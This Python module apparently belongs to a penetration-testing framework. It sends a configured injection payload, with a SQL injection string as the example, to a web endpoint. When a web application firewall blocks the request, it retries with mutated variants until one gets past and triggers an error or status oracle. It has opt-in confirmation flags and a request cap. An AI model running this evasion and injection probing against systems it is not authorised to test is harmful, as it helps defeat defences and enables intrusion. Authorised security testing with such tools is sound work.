#!/usr/bin/env python3
"""waf_evolve.py - opt-in WAF-aware payload retry with an application oracle.

A WAF bypass is not a finding. The engine reports only when a mutated payload
still reaches the configured oracle (error, status, time, reflection).

Config (--waf waf.json):

{
  "confirm": true,
  "allow_waf_evasion": true,
  "endpoint": "/search",
  "method": "POST",
  "transport": "json",
  "param": "q",
  "payload": "' OR 1=1--",
  "baseline": "test",
  "kind": "sql",
  "oracle": {"status": [500], "regex": "SQLITE_ERROR"},
  "max_requests": 30
}
"""
import json
import re
from typing import List
from urllib.parse import quote, urljoin

import requests

import mutate
import waf as waf_mod

try:
    from modules._differential import probe_reachable, unreachable_report
except ImportError:  # direct execution from modules/
    from _differential import probe_reachable, unreachable_report

requests.packages.urllib3.disable_warnings()
FINDINGS = []
_SEEN = set()


def finding(severity, title, url, detail="", evidence="", confidence="confirmed"):
    key = (title, url)
    if key in _SEEN:
        return None
    _SEEN.add(key)
    f = {"module": "waf_evolve", "severity": severity, "title": title,
         "url": url, "detail": detail, "evidence": (evidence or "")[:500],
         "confidence": confidence}
    FINDINGS.append(f)
    print(f"\033[1;31m[{severity}]\033[0m {title} :: {detail}", flush=True)
    return f


def _send(session, endpoint, method, transport, param, value, headers=None):
    headers = headers or {}
    if method == "GET":
        sep = "&" if "?" in endpoint else "?"
        url = f"{endpoint}{sep}{param}={quote(value, safe='%')}"
        return session.get(url, headers=headers, timeout=15, verify=False)
    if transport == "json":
        return session.request(method, endpoint, json={param: value},
                               headers=headers, timeout=15, verify=False)
    return session.request(method, endpoint, data={param: value},
                           headers=headers, timeout=15, verify=False)


def _matches(resp, oracle):
    if resp is None:
        return False
    statuses = oracle.get("status") or []
    if statuses and resp.status_code in statuses:
        return True
    pattern = oracle.get("regex") or oracle.get("contains")
    if pattern and re.search(pattern, resp.text or "", re.I):
        return True
    return False


def run(targets: List[str], waf: str = None, auth_token: str = None):
    if not waf:
        print("[SKIP] waf_evolve: no --waf config", flush=True)
        return []
    try:
        cfg = json.load(open(waf))
    except Exception as e:  # noqa: BLE001
        print(f"[ERROR] waf_evolve: cannot read config: {e}", flush=True)
        return []
    if cfg.get("confirm") is not True or cfg.get("allow_waf_evasion") is not True:
        print("[REFUSE] waf_evolve: confirm and allow_waf_evasion must be true",
              flush=True)
        return []
    method = str(cfg.get("method") or "GET").upper()
    transport = str(cfg.get("transport") or "json").lower()
    param = str(cfg.get("param") or "q")
    payload = str(cfg.get("payload") or "'")
    baseline_value = str(cfg.get("baseline") or "test")
    oracle = cfg.get("oracle") or {"status": [500]}
    max_requests = int(cfg.get("max_requests", 30))

    session = requests.Session()
    session.headers.update({"User-Agent": "Mozilla/5.0 (Pentest; RedTeam/1.0)"})
    if auth_token:
        session.headers["Authorization"] = f"Bearer {auth_token}"

    for base in targets:
        ok, why = probe_reachable(session, base)
        if not ok:
            unreachable_report(__name__, base, why)
            continue
        path = cfg.get("endpoint") or "/"
        endpoint = path if str(path).startswith(("http://", "https://")) else urljoin(base, path)
        headers = cfg.get("headers") or {}

        base_resp = _send(session, endpoint, method, transport, param,
                          baseline_value, headers)
        if _matches(base_resp, oracle):
            print(f"[skip] waf_evolve: baseline already matches oracle "
                  f"({base_resp.status_code})", flush=True)
            continue

        sent = 0
        raw = _send(session, endpoint, method, transport, param, payload, headers)
        sent += 1
        if _matches(raw, oracle):
            finding("HIGH", "Payload reached oracle (no WAF block)", endpoint,
                    f"status={raw.status_code}; no mutation required",
                    (raw.text or "")[:300])
            continue
        raw_block = waf_mod.detect(raw)
        if not raw_block["blocked"]:
            print(f"[skip] waf_evolve: raw payload rejected but no WAF signature "
                  f"({raw.status_code})", flush=True)
            continue
        print(f"[*] WAF block: {raw_block['reason']}", flush=True)

        for label, value in mutate.variants(payload, cfg.get("kind", "auto")):
            if sent >= max_requests:
                break
            sent += 1
            r = _send(session, endpoint, method, transport, param, value, headers)
            block = waf_mod.detect(r)
            if block["blocked"]:
                continue
            if _matches(r, oracle):
                finding("HIGH", f"WAF bypass: payload reached oracle ({label})",
                        endpoint,
                        f"mutation={label}; status={r.status_code}",
                        (r.text or "")[:400])
                break
    return FINDINGS


if __name__ == "__main__":
    import sys
    print(run(sys.argv[1:]))
